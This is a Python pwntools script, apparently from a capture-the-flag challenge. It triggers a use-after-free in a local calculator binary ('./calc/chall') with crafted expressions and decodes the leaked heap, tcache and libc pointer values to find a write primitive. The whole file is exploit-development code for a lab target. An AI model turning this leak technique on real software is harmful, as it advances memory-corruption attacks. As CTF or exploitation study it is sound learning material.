#!/usr/bin/env python3
"""
Test exactly which offset we read from in UAF

Theory:
- "3" is at index 1 in the cap=2 vector
- When cap=2 is freed, offset 16 should have [0][0]
- But we're getting tcache metadata, suggesting offset 0

Let's test with different expression patterns to verify.
"""
from pwn import *

context.log_level = 'info'

def conn():
    return process('./calc/chall')

def send_expr(p, expr):
    p.recvuntil(b'Enter expression (or quit): ')
    p.sendline(expr.encode() if isinstance(expr, str) else expr)
    line = p.recvline()
    if b'Result = ' in line:
        result = line.split(b'Result = ')[1].strip()
        try:
            return int(result.decode())
        except:
            return result.decode()
    return None

def to_unsigned_128(val):
    if val < 0:
        return val + (1 << 128)
    return val

def test_pattern(pattern, expected_right, description):
    """Test a UAF pattern and analyze what we read"""
    p = conn()

    log.info(f"\n=== {description} ===")
    log.info(f"Expression: '{pattern}'")
    log.info(f"Expected result: {expected_right} (if no UAF)")

    r = send_expr(p, pattern)
    log.info(f"Actual result: {r}")

    if r != expected_right:
        leaked = to_unsigned_128(r)
        log.success(f"UAF detected! Raw leaked value: {hex(leaked)}")

        low = leaked & ((1 << 64) - 1)
        high = (leaked >> 64) & ((1 << 64) - 1)

        log.info(f"  Low 64 bits:  {hex(low)}")
        log.info(f"  High 64 bits: {hex(high)}")

        # Check characteristics
        if low == 0 and high == 0:
            log.info("  -> Both zero! Write primitive available")
        elif low > 0x500000000000 and low < 0x600000000000:
            log.info("  -> Low looks like heap pointer (tcache safe-linking)")
        elif low > 0x7f0000000000:
            log.info("  -> Low looks like libc pointer!")
        else:
            log.info(f"  -> Low is unexpected value")

        if high > 0x500000000000 and high < 0x600000000000:
            log.info("  -> High looks like heap/tcache key")
    else:
        log.warning("No UAF - result is correct")

    p.close()
    return r

# Test 1: Fresh start, "1+2+3"
# Index layout:
# 0: "1+2+3" (main adds first)
# 1: "3" (evalAtom adds right operand)
# Then left side "1+2" is processed, causing realloc
# ref to "3" at index 1 becomes dangling
test_pattern("1+2+3", 6, "Fresh: 1+2+3 (target '3' at idx 1)")

# Test 2: Pre-add "3", then trigger
# Index layout:
# 0: "3" (pre-added)
# 1: "1+2+3" (main adds)
# evalAtom: ref to "3" at index 0
# Realloc during "1+2" processing
# ref at index 0 -> offset 0 -> tcache metadata
p2 = conn()
send_expr(p2, "3")  # Pre-add at index 0
log.info("\n=== Pre-added '3', then '1+2+3' ===")
r = send_expr(p2, "1+2+3")
expected = 6
log.info(f"Result: {r} (expected {expected})")
if r != expected:
    leaked = to_unsigned_128(r - 3)  # Subtract the RIGHT operand value
    log.success(f"UAF! Subtracting right(3): {hex(leaked)}")
else:
    log.warning("No UAF")
p2.close()

# Test 3: Simple pattern with known operands
# "NEW+0" where NEW triggers realloc and we read "0"
p3 = conn()
log.info("\n=== '0' then '1+2+0' ===")
send_expr(p3, "0")  # index 0
r = send_expr(p3, "1+2+0")  # Should UAF on "0" at index 0
expected = 3  # 1+2+0 = 3
log.info(f"Result: {r} (expected {expected})")
if r != expected:
    # The result is left + right, where right was read from freed memory
    # right should be 0 but we read garbage
    leaked = to_unsigned_128(r)  # The full value includes left+UAF_garbage
    log.success(f"UAF! Full result: {hex(leaked)}")
    # Assuming left="1+2"=3, the UAF value = result - 3
    uaf_val = to_unsigned_128(r - 3)
    log.info(f"  UAF value (result - 3): {hex(uaf_val)}")
else:
    log.warning("No UAF")
p3.close()

log.info("\n=== Analysis ===")
log.info("If we see tcache metadata, offset is 0 (index 0)")
log.info("If we see [0][0], offset is 16+ (index 1+) and write primitive works")
